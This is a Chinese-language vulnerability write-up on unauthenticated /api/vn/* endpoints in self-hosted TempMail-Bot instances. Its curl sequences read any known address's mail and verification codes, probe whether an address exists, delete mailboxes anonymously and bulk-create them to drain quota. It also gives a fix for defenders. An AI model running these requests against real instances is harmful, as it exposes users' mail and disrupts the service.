# 自建 TempMail-Bot（vnproxy）实例 /api/vn/* 全链无鉴权

## 原理

TempMail-Bot 的 `/api/vn/*` 是一层 Python 反向代理（`vnproxy.py`），把运营方上游临时邮箱服务包成 JSON 接口：

- `vn` 分支 → 运营方 `tempmail.id.vn` 账号池
- `lv` 分支 → 上游 luuvan catch-all 收件箱

`do_GET` / `do_POST` 里没有任何会话、Cookie、Token、签名校验分支。地址本身就是唯一凭证（上游前端注释原话：「地址本身就是读信凭证…读信接口完全匿名」）。

## 前置条件

- 目标 443 可达（本机有系统代理时一律 `--noproxy '*'`）
- 无需账号、无需 Cookie / Authorization / Token
- 需要一个**已知的**邮箱地址（没有列表接口，不能枚举前缀）

## 指纹确认

```bash
H=https://<HOST>
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$H/"
# SPA 外壳，引用 /assets/index-<hash>.js
curl -sk --noproxy '*' "$H/assets/index-<hash>.js" | grep -o 'api/vn[a-z/]*' | sort -u
# 命中 /api/vn/messages、/api/vn/delete、/api/vn/lv/messages 等
```

## 请求序列

### 1) 域名清单（两条分支都取）

```bash
curl -sk --noproxy '*' "$H/api/vn/domains"
# 200 {"success":true,"message":"ok","data":["tempmail.id.vn","1trick.net",...]}

curl -sk --noproxy '*' "$H/api/vn/lv/domains"
# 200 {"success":true,"message":"ok","data":["n0ai.cloud","animee.tokyo","vibecoder.io.vn","luuvan.site",...]}
```

### 2) 按地址读信（核心，地址即凭证）

```bash
# vn 分支：只对本实例池内已存在地址有效
curl -sk --noproxy '*' "$H/api/vn/messages?address=<addr>@<vn域>"

# lv 分支：任意地址（含非 luuvan 域）都直查上游 catch-all
curl -sk --noproxy '*' "$H/api/vn/lv/messages?address=<任意addr>@<luuvan域>"
```

200 且 `data` 为 messages 数组即成立；上游有信时原样返回发件人、主题、正文、验证码。

### 3) 地址存在性 oracle（无副作用，用不存在的地址）

```bash
curl -sk --noproxy '*' -X POST "$H/api/vn/resolve" \
  -H 'Content-Type: application/json' -d '{"address":"<probe>@<domain>"}'
# 200 + data 非空 = 该地址在池内存在
# 404 {"success":false,"message":"邮箱不存在或已被回收","kind":"notfound","data":null} = 不存在
```

### 4) 匿名删信 / 删号

```bash
curl -sk --noproxy '*' -X POST "$H/api/vn/delete" \
  -H 'Content-Type: application/json' -d '{"address":"<addr>@<domain>"}'
```

调用链 `handle_delete → vnpool.delete(address) → resolve 全槽扫描 → tempmailedu.delete_mailboxes`，**全程没有归属校验**：知道地址就能删。对真实地址执行会真删，验证链路可达请只用不存在的地址（返回 404 `{"message":"邮箱不存在"}` 即证明处理器匿名可达）。

### 5) 匿名建号（消耗上游配额）

```bash
curl -sk --noproxy '*' -X POST "$H/api/vn/create" \
  -H 'Content-Type: application/json' -d '{}'
```

上游账号配额一般是 900 读/月/账号、50 邮箱/账号；匿名批量建号可把运营方配额吃干。

## 判据表

| 现象 | 结论 |
|---|---|
| `/api/vn/messages?address=` → 200 `{"success":true,"data":[…]}` | 未授权读信成立 |
| `/api/vn/lv/messages?address=` → 200，任意域地址均有响应 | luuvan 分支完全匿名直查上游 |
| `/api/vn/messages?address=admin@<运营方自有域>` → 404 notfound | 阴性对照成立：vn 分支只认池内地址，读不到运营方邮件 |
| `POST /api/vn/resolve` 200/404 二态 | 地址存在性 oracle |
| `POST /api/vn/delete` 对不存在地址 404、对真实地址 200 | 匿名删除链路可达 |
| 附 `Authorization`/Cookie 后行为不变 | 鉴权确实不存在，不是我们绕过的 |

## 影响面与边界

- 有：按地址读信、按地址删信、生成精确的地址存在性 oracle。
- 有：匿名建号耗尽上游 API 配额（可用性影响）。
- 无：地址枚举。没有列表接口，只有 `domains` 能拿到域名，前缀拿不到 —— 攻击面是「已知地址」。
- 无：读运营方自有域邮件。自有地址不在任一上游域内，`/api/vn/messages` 直接 404。

## 源码依据

- 上游公开仓库 `SzeMeng76/TempMail-Bot`（HEAD 2570e3b）：`vnproxy.py` 的 `do_GET/do_POST` 无任何鉴权分支；`handle_delete → vnpool.delete → resolve 全槽扫描 → tempmailedu.delete_mailboxes` 无归属校验；`handle_messages → resolve 全槽扫描 → 用运营方 API key 读信`。
- 前端 `frontend/src/lib/luuvan.ts` 注释明写「地址本身就是读信凭证…读信接口完全匿名」。
- 线上 bundle 与仓库同构（比对 md5 可确认版本）。

## 修法（给防守方的一条）

`vnproxy.py` 的所有 `/api/vn/*` 处理器前置一层签名/Cookie 校验，并给 mailbox 记录加归属（owner token）；`delete` / `resolve` 必须校验归属，`create` 按 IP + 时间窗限额。